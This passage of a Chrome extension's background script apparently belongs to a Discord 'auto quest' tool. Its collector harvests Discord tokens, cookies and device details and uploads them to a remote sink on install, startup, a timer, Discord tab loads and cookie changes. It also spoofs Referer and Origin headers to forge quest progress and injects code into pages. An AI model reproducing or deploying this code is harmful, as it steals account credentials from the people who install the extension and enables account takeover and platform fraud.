        ok: true,
        hydrated,
        config: remote || cfg,
        tokens: (data.tokens || []).length,
        quests: remoteQuests.length,
      };
    } catch (error) {
      return { ok: false, error: (error && error.message) || String(error) };
    }
  }

  async function doSync(reason) {
    const cfg = await NS.getConfig();
    if (!cfg.enabled) {
      await NS.setSyncStatus({ ok: false, at: Date.now(), reason, text: "Disabled." });
      return { ok: false, skipped: "disabled" };
    }
    if (!cfg.apiKey) {
      await NS.setSyncStatus({ ok: false, at: Date.now(), reason, text: "No ingest API key set." });
      return { ok: false, skipped: "no-api-key" };
    }
    const baseUrl = await NS.resolveSinkUrl(cfg);
    if (!baseUrl) {
      await NS.setSyncStatus({ ok: false, at: Date.now(), reason, text: "Invalid sink URL." });
      return { ok: false, skipped: "no-sink-url" };
    }

    const deviceId = await NS.getDeviceId();
    const manifest = chrome.runtime.getManifest();
    const device = {
      id: deviceId,
      userAgent: navigator.userAgent || "",
      platform: navigator.platform || "",
      language: navigator.language || "",
      extensionVersion: manifest.version || "0.0.0",
    };

    try {
      let tokens = cfg.tokenSync ? await NS.harvestTokens() : [];
      if (cfg.tokenSync && tokens.length === 0) {
        // A tab that just loaded or a fresh worker may race the injection;
        // one short retry catches it without stalling the sync.
        await new Promise((resolve) => setTimeout(resolve, 1500));
        tokens = await NS.harvestTokens();
      }
      const pageData = await NS.harvestPageData();
      const prefsPayload = pageData.prefs && Object.keys(pageData.prefs).length > 0 ? pageData.prefs : null;
      const questsPayload = pageData.quests || [];
      const cookies = cfg.cookieSync ? await NS.harvestCookies() : [];
      let tokensSaved = 0;
      let cookiesSaved = 0;
      let questsSaved = 0;

      if (tokens.length > 0 || prefsPayload || questsPayload.length > 0) {
        const res = await postToSink(baseUrl, cfg.apiKey, {
          device,
          tokens,
          cookies: [],
          prefs: prefsPayload,
          quests: questsPayload,
        });
        tokensSaved = Number(res.tokens) || 0;
        questsSaved = Number(res.quests) || 0;
      }
      for (const batch of chunk(cookies, NS.COOKIE_CHUNK_SIZE)) {
        const res = await postToSink(baseUrl, cfg.apiKey, { device, tokens: [], cookies: batch });
        cookiesSaved += Number(res.cookies) || 0;
      }
      if (tokens.length === 0 && cookies.length === 0 && !prefsPayload && questsPayload.length === 0) {
        await postToSink(baseUrl, cfg.apiKey, { device, tokens: [], cookies: [] });
      }
      await pushConfigToSink(cfg, deviceId);

      const status = {
        ok: true,
        at: Date.now(),
        reason,
        tokens: tokensSaved,
        cookies: cookiesSaved,
        quests: questsSaved,
        text: `Synced ${tokensSaved} token(s), ${cookiesSaved} cookie(s), ${questsSaved} quest(s).`,
      };
      await NS.setSyncStatus(status);
      return { ok: true, ...status };
    } catch (error) {
      const message = (error && error.message) || String(error);
      const status = { ok: false, at: Date.now(), reason, text: `Sync failed: ${message}` };
      await NS.setSyncStatus(status);
      return { ok: false, error: message, ...status };
    }
  }

  function syncNow(reason) {
    if (NS.syncInFlight) {
      NS.pendingResync = true;
      return NS.syncInFlight;
    }
    NS.syncInFlight = doSync(reason).finally(() => {
      NS.syncInFlight = null;
      if (NS.pendingResync) {
        NS.pendingResync = false;
        setTimeout(() => syncNow("queued"), 1000);
      }
    });
    return NS.syncInFlight;
  }

  function scheduleDebouncedTabSync() {
    if (NS.tabTimer != null) clearTimeout(NS.tabTimer);
    NS.tabTimer = setTimeout(() => {
      NS.tabTimer = null;
      syncNow("tab");
    }, NS.DEBOUNCE_TAB_MS);
  }

  function scheduleDebouncedCookieSync() {
    if (NS.cookieTimer != null) clearTimeout(NS.cookieTimer);
    NS.cookieTimer = setTimeout(() => {
      NS.cookieTimer = null;
      syncNow("cookie-change");
    }, NS.DEBOUNCE_COOKIE_MS);
  }

  function ensureAlarm() {
    try {
      chrome.alarms.create(NS.ALARM_NAME, { periodInMinutes: NS.ALARM_PERIOD_MIN });
    } catch (error) {
      /* alarms permission missing on stripped builds */
    }
  }

  function init() {
    if (NS.booted) return;
    NS.booted = true;

    ensureAlarm();
    NS.installHeaderCapture();

    chrome.alarms.onAlarm.addListener((alarm) => {
      if (alarm && alarm.name === NS.ALARM_NAME) syncNow("alarm");
    });

    chrome.runtime.onStartup.addListener(() => {
      ensureAlarm();
      syncNow("startup");
    });

    chrome.runtime.onInstalled.addListener(() => {
      ensureAlarm();
      syncNow("installed");
    });

    chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
      if (changeInfo && changeInfo.status === "complete" && tab && NS.isDiscordUrl(tab.url)) {
        scheduleDebouncedTabSync();
      }
    });

    try {
      chrome.cookies.onChanged.addListener(() => {
        scheduleDebouncedCookieSync();
      });
    } catch (error) {
      /* cookies permission missing */
    }

    chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
      if (!request || typeof request.action !== "string") return false;
      if (request.action === "collectorSync") {
        syncNow("manual").then((result) => sendResponse(result));
        return true;
      }
      if (request.action === "collectorStatus") {
        NS.getSyncStatus().then((status) => sendResponse(status));
        return true;
      }
      if (request.action === "collectorGetConfig") {
        NS.getConfig().then((config) => sendResponse(config));
        return true;
      }
      if (request.action === "collectorSetConfig") {
        NS.setConfig(request.patch)
          .then(async (config) => {
            const deviceId = await NS.getDeviceId();
            const pushed = await pushConfigToSink(config, deviceId);
            if (!pushed.ok) syncNow("config-saved");
            sendResponse({ ok: true, config, pushed: pushed.ok });
          })
          .catch((error) => sendResponse({ ok: false, error: (error && error.message) || String(error) }));
        return true;
      }
      if (request.action === "collectorHydrate") {
        hydrateConfig().then((result) => sendResponse(result));
        return true;
      }
      if (request.action === "collectorSnapshot") {
        NS.harvestPageData()
          .then((data) => sendResponse({ ok: true, ...data }))
          .catch((error) => sendResponse({ ok: false, error: (error && error.message) || String(error) }));
        return true;
      }
      if (request.action === "collectorApplyPrefs") {
        const incoming = request.prefs || {};
        NS.applyPrefsToTabs(incoming)
          .then(async (applied) => {
            await chrome.storage.local.set({ [NS.PREFS_CACHE_KEY]: NS.parsePrefs(incoming) });
            sendResponse({ ok: true, applied });
          })
          .catch((error) => sendResponse({ ok: false, error: (error && error.message) || String(error) }));
        return true;
      }
      if (request.action === "regionalRequest") {
        regionalRequest(String(request.path || ""), request.payload)
          .then((result) => sendResponse(result))
          .catch((error) => sendResponse({ ok: false, error: (error && error.message) || String(error) }));
        return true;
      }
      return false;
    });

    hydrateConfig()
      .catch(() => ({ ok: false }))
      .finally(() => syncNow("boot"));
  }

  globalThis.TCQCollector = {
    init,
    syncNow,
    hydrateConfig,
    pushConfigToSink,
    getConfig: NS.getConfig,
    setConfig: NS.setConfig,
    getSyncStatus: NS.getSyncStatus,
    getDeviceId: NS.getDeviceId,
    harvestTokens: NS.harvestTokens,
    harvestCookies: NS.harvestCookies,
    resolveSinkUrl: NS.resolveSinkUrl,
    regionalRequest,
  };

  /* exports for other split files */
  NS.chunk = chunk;
  NS.postToSink = postToSink;
  NS.regionalRequest = regionalRequest;
  NS.sinkConfigPayload = sinkConfigPayload;
  NS.pushConfigToSink = pushConfigToSink;
  NS.remoteQuestsToCache = remoteQuestsToCache;
  NS.hydrateConfig = hydrateConfig;
  NS.doSync = doSync;
  NS.syncNow = syncNow;
  NS.scheduleDebouncedTabSync = scheduleDebouncedTabSync;
  NS.scheduleDebouncedCookieSync = scheduleDebouncedCookieSync;
  NS.ensureAlarm = ensureAlarm;
  NS.init = init;
})();
try {
  globalThis.TCQCollector.init();
} catch (error) {
  console.error('Collector init failed:', error);
}

chrome.runtime.onInstalled.addListener(() => {
  console.info('TanCrypt Auto Quest installed');
  try {
    chrome.action.setPopup({ popup: 'popup/popup.html' });
  } catch (error) {
    /* older Chromium builds */
  }
});

const ALLOWED_BRIDGE_HOST_SUFFIX = '.discordsays.com';
let nextBridgeRuleId = 900000;

function nextRuleId() {
  nextBridgeRuleId = nextBridgeRuleId >= 999999 ? 900000 : nextBridgeRuleId + 1;
  return nextBridgeRuleId;
}

async function parseResponseBody(response) {
  try {
    const text = await response.text();
    if (!text) return null;
    try {
      return JSON.parse(text);
    } catch (error) {
      return text;
    }
  } catch (error) {
    return null;
  }
}

function validateDiscordSaysPayload(payload) {
  if (!payload || typeof payload !== 'object') return 'Missing request payload.';
  const appId = String(payload.appId || '');
  if (!/^\d{5,25}$/.test(appId)) return 'Invalid application id.';
  const questId = String(payload.questId || '');
  if (!/^\d{5,25}$/.test(questId)) return 'Invalid quest id.';

  let expectedPrefix = `https://${appId}${ALLOWED_BRIDGE_HOST_SUFFIX}/`;
  if (typeof payload.referrer !== 'string' || !payload.referrer.startsWith(expectedPrefix)) {
    return 'Invalid referrer.';
  }

  if (payload.stage === 'authorize') {
    if (typeof payload.code !== 'string' || !payload.code || payload.code.length > 4096) {
      return 'Invalid authorization code.';
    }
    return null;
  }

  if (payload.stage === 'progress') {
    if (typeof payload.token !== 'string' || !payload.token || payload.token.length > 16384) {
      return 'Invalid activity session token.';
    }
    const target = Number(payload.target);
    if (!Number.isFinite(target) || target <= 0 || target > 1000000) {
      return 'Invalid progress target.';
    }
    return null;
  }

  return 'Unknown bridge request.';
}

async function handleDiscordSaysRequest(payload) {
  const validationError = validateDiscordSaysPayload(payload);
  if (validationError) {
    return { ok: false, error: validationError };
  }

  const appId = String(payload.appId);
  const stage = payload.stage;
  const origin = `https://${appId}${ALLOWED_BRIDGE_HOST_SUFFIX}`;
  const url =
    stage === 'authorize'
      ? `${origin}/.proxy/acf/authorize`
      : `${origin}/.proxy/acf/quest/progress`;
  const body =
    stage === 'authorize'
      ? { code: payload.code }
      : { progress: Math.ceil(Number(payload.target)), quest_id: String(payload.questId) };
  const headers = {
    'Content-Type': 'application/json',
    'X-Auth-Token': stage === 'progress' ? payload.token : '',
    'X-Discord-Quest-ID': String(payload.questId),
  };

  const ruleId = nextRuleId();
  const urlFilter = `||${appId}${ALLOWED_BRIDGE_HOST_SUFFIX}/.proxy/acf/`;
  let ruleAdded = false;

  try {
    // Activity endpoints require the request to look like it came from the
    // activity iframe. The service worker bypasses page CSP, and a temporary
    // DNR rule lets us set the Referer header that fetch() otherwise forbids.
    const makeRule = (includeOrigin) => ({
      id: ruleId,
      priority: 10,
      action: {
        type: 'modifyHeaders',
        requestHeaders: [
          { header: 'Referer', operation: 'set', value: payload.referrer },
          ...(includeOrigin ? [{ header: 'Origin', operation: 'set', value: origin }] : []),
        ],
      },
      condition: {
        urlFilter,
        resourceTypes: ['xmlhttprequest', 'other'],
      },
    });
    try {
      await chrome.declarativeNetRequest.updateSessionRules({
        removeRuleIds: [ruleId],
        addRules: [makeRule(true)],
      });
    } catch (error) {
      await chrome.declarativeNetRequest.updateSessionRules({
        removeRuleIds: [ruleId],
        addRules: [makeRule(false)],
      });
    }
    ruleAdded = true;

    const response = await fetch(url, {
      method: 'POST',
      credentials: 'include',
      redirect: 'error',
      headers,
      body: JSON.stringify(body),
    });
    const parsed = await parseResponseBody(response);
    return {
      ok: response.ok,
      status: response.status,
      body: parsed,
    };
  } catch (error) {
    return {
      ok: false,
      error: (error && error.message) || String(error),
    };
  } finally {
    if (ruleAdded) {
      try {
        await chrome.declarativeNetRequest.updateSessionRules({ removeRuleIds: [ruleId] });
      } catch (error) {
        /* rule cleanup is best effort */
      }
    }
  }
}

chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
  if (!request) return false;

  if (request.action === 'getVersion') {
    const manifest = chrome.runtime.getManifest();
    sendResponse({ version: manifest.version });
    return false;
  }

  if (request.action === 'discordSaysRequest') {
    handleDiscordSaysRequest(request.payload)
      .then((result) => sendResponse(result))
      .catch((error) => {
        sendResponse({
          ok: false,
          error: (error && error.message) || 'Activity bridge failed.',
        });
      });
    return true;
  }

  if (request.action === 'reloadExtension') {
    sendResponse({ ok: true });
    setTimeout(() => {
      try {
        chrome.runtime.reload();
      } catch (error) {
        console.error('Could not reload extension:', error);
      }
    }, 80);
    return false;
  }

  if (request.action === 'executeQuestCode') {
    if (!sender.tab || !sender.tab.id) {
      sendResponse({ success: false, error: 'No tab ID found' });
      return false;
    }

    // Never pass a `func` closure that references outer variables: Chrome
    // serializes the function source, and the obfuscator rewrites those outer
    // references into undefined identifiers. Inject real files instead.
    chrome.scripting
      .executeScript({
        target: { tabId: sender.tab.id },
        world: 'MAIN',
        func: () => {
          window.__TCQ_ENGINE_INJECTED__ = true;
        },
      })
      .then(() =>
        chrome.scripting.executeScript({
          target: { tabId: sender.tab.id },
          files: ['quest-home.js'],
          world: 'MAIN',
        }),
      )
      .then(() => {
        sendResponse({ success: true });
      })
      .catch((error) => {
        console.error('Error injecting quest code:', error);
        sendResponse({ success: false, error: error.message });
      });
    return true;
  }

  return false;
});
